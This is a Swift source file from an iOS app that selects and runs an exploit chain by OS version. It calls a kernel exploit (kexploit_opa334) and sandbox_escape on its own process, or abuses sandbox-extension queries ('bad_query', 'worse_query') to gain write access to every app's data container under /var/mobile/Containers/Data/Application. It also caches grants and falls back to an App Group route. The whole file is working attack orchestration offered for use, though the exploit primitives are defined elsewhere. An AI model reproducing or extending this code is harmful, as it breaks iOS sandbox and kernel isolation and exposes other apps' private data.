import Darwin
import Foundation

/// The access chain selected for this build.
enum SandboxBackend: String {
    case kernel
    case badQuery = "bad_query"
    case worseQuery = "worse_query"
    case unsupported

    var displayName: String { rawValue }

    var title: String {
        switch self {
        case .kernel: return "kernel"
        case .badQuery: return "bad_query"
        case .worseQuery: return "worse_query"
        case .unsupported: return "sin ruta"
        }
    }
}

/// One place for every sandbox grant.
///
/// Callers keep an opaque `Int64` handle and never branch per backend:
/// - `kernel` patches the process sandbox once, then every POSIX call works.
/// - `bad_query` and `worse_query` return a `sandbox_extension_consume` token.
///
/// `grant` returns a synthetic handle for the kernel backend so the same
/// `handle >= 0` contract holds everywhere.
enum SandboxAccess {
    struct ProbeReport {
        let backend: SandboxBackend
        let available: Bool
        let detail: String
    }

    private static let lock = NSLock()
    private static var cachedBackend: SandboxBackend?
    private static var cachedReady: Bool?

    // The chain is a one-shot per launch: once a grant exists every caller
    // goes straight to the write. `flight` also collapses the burst of taps a
    // user produces into a single run of the exploit.
    private static let flight = NSCondition()
    private static var inFlight = false
    private static var preparedOnce = false

    // 26.0-26.6 ships bad_query, but on a few builds the class-13 token no
    // longer covers the data root. The App Group route is tried before the
    // tap is declared failed, and every later grant follows the same chain.
    private static var worseFallback = false

    static var isSimulator: Bool {
#if targetEnvironment(simulator)
        true
#else
        false
#endif
    }

    static var version: (major: Int, minor: Int, patch: Int) {
        let value = ProcessInfo.processInfo.operatingSystemVersion
        return (value.majorVersion, value.minorVersion, value.patchVersion)
    }

    static var backend: SandboxBackend {
        lock.lock()
        defer { lock.unlock() }
        if let cachedBackend { return cachedBackend }
        let v = version
        let selected: SandboxBackend
        if ExploitSupportPolicy.supportsKernel(major: v.major, minor: v.minor, patch: v.patch) {
            selected = .kernel
        } else if ExploitSupportPolicy.supportsWorseQuery(major: v.major, minor: v.minor, patch: v.patch, build: ExploitSupportPolicy.osBuild) {
            selected = .worseQuery
        } else if ExploitSupportPolicy.supportsBadQuery(major: v.major, minor: v.minor, patch: v.patch) {
            selected = .badQuery
        } else {
            selected = .unsupported
        }
        cachedBackend = selected
        return selected
    }

    static var isSupported: Bool { backend != .unsupported }

    /// Cheap capability check used by badges: the kernel chain answers from the
    /// ucred it already patched, worse_query answers with its App Group, and
    /// bad_query is version-gated until `activate()` runs.
    static var isAvailable: Bool {
        guard !isSimulator else { return false }
        switch backend {
        case .kernel: return sandbox_access_is_active() == 1
        case .badQuery: return true
        case .worseQuery: return WorseQueryEscape.available
        case .unsupported: return false
        }
    }

    /// The real answer: cached after `activate()` or the Settings probe.
    static var isReady: Bool {
        lock.lock()
        defer { lock.unlock() }
        return cachedReady ?? false
    }

    static var appGroup: String? { WorseQueryEscape.appGroup }
    static var hasAppGroup: Bool { appGroup != nil }

    static func invalidate() {
        lock.lock()
        cachedReady = nil
        lock.unlock()
    }

    /// Heals an interrupted Library/Caches swap. Called once at launch.
    static func prepare() {
        guard backend == .worseQuery else { return }
        lock.lock()
        preparedOnce = true
        lock.unlock()
        if !WorseQueryEscape.recover() {
            Diagnostics.log(.sandbox, "worse_query: la recuperación de Caches no aplicó")
        }
    }

    /// Runs the chain for the selected backend. Never call on the main thread:
    /// the kernel path takes seconds and the device may hitch.
    @discardableResult
    static func activate() -> Bool {
        guard !isSimulator else { return cache(false) }

        flight.lock()
        if isReady {
            flight.unlock()
            return true
        }
        while inFlight {
            flight.wait()
            if isReady {
                flight.unlock()
                return true
            }
        }
        inFlight = true
        flight.unlock()

        let result = runChain()

        flight.lock()
        inFlight = false
        flight.broadcast()
        flight.unlock()
        return cache(result)
    }

    private static func runChain() -> Bool {
        switch backend {
        case .kernel:
            return activateKernel()
        case .badQuery:
            let handle = grant("/var/mobile/Containers/Data/Application")
            if handle >= 0 {
                release(handle)
                return true
            }
            return false
        case .worseQuery:
            prepareOnce()
            guard hasAppGroup else { return false }
            // The group grant is what worse_query uses internally; it must not
            // be mistaken for container access. Readiness is the container
            // root, which is the path the install actually needs.
            let handle = grant("/var/mobile/Containers/Data/Application")
            if handle >= 0 {
                release(handle)
                return true
            }
            return false
        case .unsupported:
            return false
        }
    }

    /// The Caches swap repair walks the group Library. Once per launch is
    /// enough: repeating it added seconds to every apply.
    private static func prepareOnce() {
        lock.lock()
        let already = preparedOnce
        preparedOnce = true
        lock.unlock()
        guard !already else { return }
        prepare()
    }

    /// Non-destructive probe, safe to call from the Settings button.
    static func probe() -> ProbeReport {
        if isSimulator {
            return ProbeReport(
                backend: backend,
                available: false,
                detail: "Simulador: sin cadena de sandbox; usa un dispositivo."
            )
        }
        switch backend {
        case .unsupported:
            return ProbeReport(
                backend: backend,
                available: false,
                detail: "Sin cadena para iOS \(version.major).\(version.minor).\(version.patch)."
            )
        case .kernel:
            let active = sandbox_access_is_active() == 1
            cache(active)
            return ProbeReport(
                backend: backend,
                available: active,
                detail: active
                    ? "kernel activo · lectura y escritura fuera del sandbox"
                    : "kernel inactivo · pulsa PROBAR ESCAPE para lanzar la cadena"
            )
        case .badQuery:
            let handle = grant("/var/mobile/Containers/Data/Application")
            let ok = handle >= 0
            if ok { release(handle) }
            cache(ok)
            return ProbeReport(
                backend: backend,
                available: ok,
                detail: ok
                    ? "bad_query activo · concesión sobre Data/Application"
                    : "bad_query rechazó la concesión."
            )
        case .worseQuery:
            guard let group = appGroup else {
                cache(false)
                return ProbeReport(
                    backend: backend,
                    available: false,
                    detail: "Falta el App Group en la firma; pega la app con un perfil que lo incluya."
                )
            }
            // A grant on the group only proves the entitlement; the install
            // needs the container root. Reporting the group as success hid a
            // closed container behind a green badge.
            let handle = grant("/var/mobile/Containers/Data/Application")
            let ok = handle >= 0
            if ok { release(handle) }
            cache(ok)
            return ProbeReport(
                backend: backend,
                available: ok,
                detail: ok
                    ? "worse_query activo · Data/Application concedido · \(group)"
                    : "worse_query con grupo \(group), sin token sobre Data/Application."
            )
        }
    }

    // MARK: - Grants

    @discardableResult
    static func grant(_ path: String) -> Int64 {
        guard !isSimulator else { return -1 }
        let clean = normalised(path)
        guard !clean.isEmpty else { return -1 }
        switch backend {
        case .kernel:
            return sandbox_access_is_active() == 1 ? 0 : -1
        case .badQuery:
            lock.lock()
            let fallback = worseFallback
            lock.unlock()
            if !fallback {
                var buffer = Array(clean.utf8CString)
                let handle = buffer.withUnsafeMutableBufferPointer { pointer in
                    bad_query(pointer.baseAddress, true, nil, false)
                }
                if handle >= 0 { return handle }
                guard hasAppGroup else { return handle }
                // Latch the App Group route only after it actually grants.
                // A global-path refusal is common on 26.x; latching there
                // made every later per-container grant skip bad_query even
                // though bad_query would have covered the container.
                let fallbackHandle = clean.withCString { worse_query_grant($0) }
                if fallbackHandle >= 0 {
                    lock.lock()
                    worseFallback = true
                    lock.unlock()
                }
                return fallbackHandle
            }
            return clean.withCString { worse_query_grant($0) }
        case .worseQuery:
            return clean.withCString { worse_query_grant($0) }
        case .unsupported:
            return -1
        }
    }

    /// A grant for `path` only when the process cannot already write there.
    /// A sandbox extension covers the whole subtree, so after the root grant
    /// every child path is a plain POSIX call instead of another swap
    /// round-trip through containermanagerd. That round-trip was the cost.
    static func ensure(_ path: String) -> Int64 {
        guard !isSimulator else { return -1 }
        if SandboxFS.isWritable(path) { return 0 }
        return grant(path)
    }

    static func release(_ handle: Int64) {
        guard handle > 0 else { return }
        switch backend {
        case .badQuery:
            lock.lock()
            let fallback = worseFallback
            lock.unlock()
            if fallback {
                worse_query_release(handle)
            } else {
                bad_query_release(handle)
            }
        case .worseQuery: worse_query_release(handle)
        case .kernel, .unsupported: break
        }
    }

    // MARK: - Container maps

    static func pathIdentifiers() -> [String: String] {
        guard backend == .worseQuery else { return [:] }
        return WorseQueryEscape.pathIdentifiers()
    }

    static func identifierPaths() -> [String: String] {
        guard backend == .worseQuery else { return [:] }
        return WorseQueryEscape.identifierPaths()
    }

    // MARK: - Internals

    private static func activateKernel() -> Bool {
        if sandbox_access_is_active() == 1 { return true }
        Diagnostics.log(.sandbox, "kernel: lanzando kexploit_opa334…")
        let result = kexploit_opa334()
        guard result == 0 else {
            Diagnostics.log(.sandbox, "kernel: kexploit_opa334 devolvió \(result)")
            return false
        }
        let process = proc_self()
        guard process != 0 else {
            Diagnostics.log(.sandbox, "kernel: proc_self() devolvió 0")
            return false
        }
        let escaped = sandbox_escape(process)
        let active = sandbox_access_is_active() == 1
        Diagnostics.log(
            .sandbox,
            "kernel: sandbox_escape=\(escaped) activo=\(active ? "sí" : "no")"
        )
        return active
    }

    @discardableResult
    private static func cache(_ value: Bool) -> Bool {
        lock.lock()
        cachedReady = value
        lock.unlock()
        return value
    }

    private static func normalised(_ path: String) -> String {
        var clean = (path as NSString).standardizingPath
        if clean.hasSuffix("/") && clean.count > 1 {
            clean.removeLast()
        }
        return clean
    }
}
